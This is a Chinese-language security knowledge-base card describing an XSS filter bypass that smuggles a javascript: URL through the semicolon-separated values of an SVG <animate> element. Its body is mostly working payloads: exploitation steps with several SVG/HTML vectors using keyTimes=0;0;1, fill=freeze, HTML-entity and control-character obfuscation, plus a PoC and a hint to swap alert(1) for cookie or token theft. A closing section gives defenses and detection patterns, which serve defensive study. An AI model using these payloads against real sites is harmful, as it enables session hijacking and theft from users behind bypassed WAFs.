---
id: web-generic-xss-svg-animate-values-smuggling-keytimes-fill
title: 'SVG animate values 多值走私绕过 WAF：keyTimes=0;0;1 跳过安全值或 fill=freeze 停在 javascript: 载荷，配合 HTML 实体与控制字符混淆'
type: scenario
domain: web
path: web/generic/xss
technique: svg-animate-values-multi-value-smuggling-waf-bypass
tags:
- xss
- waf-bypass
- svg
- animation
- filter-bypass
- encoding
- html-parser
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1193
  verified_at: '2026-12-13T22:33:34+08:00'
  notes: 已对照原文全文与1张图片核对：values 分号多值走私、keyTimes=0;0;1 跳过首值、fill=freeze+dur=1ms 停末值、HTML 实体与控制字符 0x01-0x20 混淆、各 payload 均与原文一致；MDN 图证实无 dur 时简单时长无限期。与既有 svg-animation-blacklist-bypass 卡绕过层不同（黑名单枚举 vs WAF 单 URL 解析多值走私），dedup_review 成立，保留。原文声明 Firefox/Chrome 实测
url: /docs/web/generic/xss/web-generic-xss-svg-animate-values-smuggling-keytimes-fill/
draft: false
kb_aliases:
- animate values 多值走私
- values 分号绕过 WAF
- keyTimes 0;0;1 XSS
- fill=freeze XSS
- javascript 协议控制字符混淆
- SVG animate WAF bypass
---

## 一句话结论

当 WAF 把 `<animate>` 的 `values` 属性当作单个 URL 字符串检测时，可把 `javascript:alert(1)` 作为分号分隔的中间或末尾值走私进去（如 `values="https://safe-url?;javascript:alert(1);0"`），再用 `keyTimes=0;0;1` 让动画直接跳过第一个安全值，或用 `fill=freeze` + 极短 `dur` 让动画结束时停在最后一个 `javascript:` 值；动画在运行期把 `<a>` 的 href 写成 `javascript:` URL，点击即执行。

## 原理

- SVG `<animate attributeName=href>` 能在运行期改写目标元素的 href 属性；`values` 属性按分号分隔多个值，`keyTimes` 与之一一对应，决定动画在什么时间点使用哪个值。
- WAF 常把 `values` 当成一个整体 URL 字符串来检查（正则或 URL 解析），对"分号分隔的多值列表"处理不当，把整段当成含安全 URL 的合法值放行；浏览器却按分号拆成多个值逐个应用，恶意值因此被"走私"过检测。
- `keyTimes=0;0;1`：第一个时间点为 0 的第一个值只持续零时长、被直接跳过，动画从第二个值（`javascript:`）开始并保持。由于"无 `dur` 属性时简单时长默认无限期"，还可以去掉 `dur` 与 `repeatCount` 进一步缩短 payload。
- `fill=freeze`：动画结束后保留最后一帧，把 `javascript:` 放在最后一个值，`dur=1ms` 让第一帧（安全 URL）几乎不可见；`fill=remove` 则回到第一帧，不适用于本手法。
- 混淆层：`values` 中任意字符可做 HTML 实体编码（`j&#97;v&#x61;script:`），让基于明文的 WAF 规则失效而浏览器解码后照常执行；HTML 规范还允许 `javascript:` 协议标识符前出现 0x01-0x20 范围内的控制字符（如 `&#11;`），浏览器解析时忽略它们，继续识别为 `javascript:`。
- 这些向量均需要受害者点击承载 `javascript:` 链接的 `<a>` 文本（用户交互型 XSS），原文在 Firefox 与 Chrome 上实测通过。

## 触发条件

- 注入点允许插入 SVG/HTML 且尖括号、引号未被编码或可逃逸。
- WAF/过滤器只按单个 URL 检查 `values` 属性，没有先按分号拆分再逐值校验，也未识别 `keyTimes`/`fill` 等动画属性的语义。
- 页面允许 `javascript:` URL，且受害者会点击 SVG 文本链接。
- 无 CSP 或 CSP 允许内联脚本（`javascript:` URL 的执行受 `script-src`/`unsafe-inline` 影响）。

## 利用步骤

1. 使用基础向量，把恶意值夹在多个安全值中间，并用 `keyTimes=0;0;1` 跳过第一个值：

```html
<svg><animate xlink:href=#xss attributeName=href dur=5s repeatCount=indefinite keytimes=0;0;1 values="https://safe-url?;javascript:alert(1);0" /><a id=xss><text x=20 y=20>XSS</text></a>
```

2. 缩短 payload：去掉 `dur`/`repeatCount`，利用无 `dur` 时动画无限期持续的默认行为：

```html
<svg><animate xlink:href=#xss attributeName=href keyTimes=0;0;1 values="http://isec.pl;javascript:alert(1);X" /><a id=xss><text x=20 y=20>XSS</text></a>
```

3. 备选路径 `fill=freeze`：把恶意值放在最后一个，`dur=1ms` 让安全值一闪而过：

```html
<svg><animate xlink:href=#xss attributeName=href fill=freeze dur=1ms values="http://isec.pl;javascript:alert(1)" /><a id=xss><text x=20 y=20>XSS</text></a>
```

4. 需要绕过明文规则时，对 `values` 做 HTML 实体编码或加控制字符：

```html
<svg><animate xlink:href=#xss attributeName=href fill=freeze dur=1ms values="http://isec.pl;j&#97;v&#x61;script:alert(1)" /><a id=xss><text x=20 y=20>XSS</text></a>
```

```html
<svg><animate xlink:href=#xss attributeName=href values="&#11;javascript:alert(1)" /><a id=xss><text x=20 y=20>XSS</text></a>
```

5. 点击页面上的 XSS 文本触发执行；实战把 `alert(1)` 换成读取 cookie/token 并外带的代码。

## PoC

最小可执行示例（保存为 html 本地打开，点击 "XSS" 弹窗）：

```html
<svg><animate xlink:href=#xss attributeName=href keyTimes=0;0;1 values="http://isec.pl;javascript:alert(1);X" /><a id=xss><text x=20 y=20>XSS</text></a>
```

## 变体与关联

- 关联：[[web-generic-xss-svg-animation-blacklist-bypass]]（同 sink：animate 运行期写 href；该卡解决标签/事件/href 黑名单的枚举绕过，本卡解决 WAF 把 values 当单个 URL 检测时的多值走私与动画语义/编码混淆，绕过层不同）。
- 变体：`fill=remove` 会在动画结束后回到第一帧，不能用于停留在恶意值。
- 变体：0x01-0x20 全部控制字符都可放在 `javascript:` 前，原文给出了 01-32 全序列的写法。
- 变体：`repeatCount=indefinite` + 常规 `dur` 与无 `dur` 的无限期默认行为等价，后者更短。

## 检测与防御

- 防御：WAF 对 `values`、`keyTimes`、`fill` 等 SVG 动画属性先按分号拆分、再做 HTML 实体解码与控制字符剥离，然后逐值校验协议白名单，而不是把整个属性当一个 URL。
- 防御：优先用标签/属性白名单或成熟 sanitizer（DOMPurify 的 SVG 配置），禁用 `<animate>`/`<set>` 对 `href`/`xlink:href` 的动画或显式禁止 `javascript:` 协议。
- 防御：CSP `script-src` 不含 `'unsafe-inline'` 可阻断 `javascript:` URL 执行；对链接协议做白名单校验。
- 检测：请求/响应中出现 `<animate`、`attributeName=href`、`values=` 内含 `javascript:`、HTML 实体化的 `javascript`（如 `j&#97;v...`）或协议前控制字符等组合特征时告警。
